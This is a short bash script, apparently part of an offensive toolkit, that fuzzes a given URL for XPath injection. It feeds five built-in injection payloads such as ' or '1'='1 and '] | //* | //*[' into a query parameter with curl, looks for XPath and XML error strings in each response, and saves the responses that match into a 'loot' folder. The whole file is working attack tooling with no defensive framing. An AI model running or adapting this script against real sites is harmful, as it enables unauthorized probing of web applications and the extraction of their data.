#!/usr/bin/env bash
set -u; U=${1:?url}; L=${WY_LOOT:-${WY_T:-/tmp/delen}/loot}; mkdir -p "$L"
case "$U" in *FUZZ*) ;; *) U="${U%/}?FUZZ=" ;; esac
while read -r P; do
  E=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$P")
  B=$(curl -sk -m 20 "${U//FUZZ/$E}" 2>/dev/null)
  if grep -qiE 'xpath|jaxen|xpathexception|xmlexception|ms\.internal\.xml|saxexception' <<<"$B"; then
    echo "XPATH $P"; echo "$B" > "$L/xpath-$(date +%H%M%S).txt"
  else echo "-    $P"; fi
done <<'EOF'
' or '1'='1
x' or 1=1 or 'x'='x
'] | //* | //*['
1 or count(//*)>0
' and 1=1 and ''='
EOF
